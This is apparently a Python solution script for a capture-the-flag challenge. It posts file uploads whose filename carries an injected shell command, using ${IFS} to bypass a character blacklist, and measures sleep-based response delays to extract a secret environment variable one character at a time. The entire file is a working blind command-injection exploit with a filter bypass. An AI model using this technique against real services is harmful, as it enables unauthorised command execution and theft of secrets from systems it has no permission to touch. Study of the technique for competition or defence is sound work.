import requests
import time

URL = "https://84760c59-fde6-4b44-a2d2-a9710a85efcd.offsec.m0lecon.it/scan"
KNOWN_FLAG = "" 

SLEEP_TIME = 1
THRESHOLD = 0.8

BLACKLIST = [34, 38, 42, 59, 124, 32, 46, 60, 62, 36, 40, 41, 126, 96, 92, 33] 
PRINTABLE_CHARS = [chr(i) for i in range(33, 127) if i not in BLACKLIST]
START_CHARS = list("ptfosecm0l{")

def check(attempt):
    payload = f"$(echo${{IFS}}$FLAG${{IFS}}|${{IFS}}grep${{IFS}}-q${{IFS}}^{attempt}${{IFS}}&&${{IFS}}sleep${{IFS}}{SLEEP_TIME})"
    files = {'specimen': (payload, b'', 'application/octet-stream')}
    
    start = time.time()
    try:
        requests.post(URL, files=files, timeout=SLEEP_TIME + 2)
    except:
        pass
    return (time.time() - start) >= THRESHOLD

print("[*] Starting sequential extraction...")

while True:
    found_in_round = False
    current_charset = START_CHARS + [c for c in PRINTABLE_CHARS if c not in START_CHARS]
    
    for char in current_charset:
        if char == "'": continue
        
        test_str = KNOWN_FLAG + char
        print(f"[/] Testing position {len(KNOWN_FLAG)+1}: {test_str}      ", end="\r", flush=True)
        
        if check(test_str):
            KNOWN_FLAG += char
            print(f"\n[+] Character confirmed! Current flag: {KNOWN_FLAG}")
            found_in_round = True
            break 
            
    if not found_in_round:
        print("\n[!] No new character found. End of search or connection error.")
        break
        
    if KNOWN_FLAG.endswith("}"):
        print(f"\n[!] Flag completed: {KNOWN_FLAG}")
        break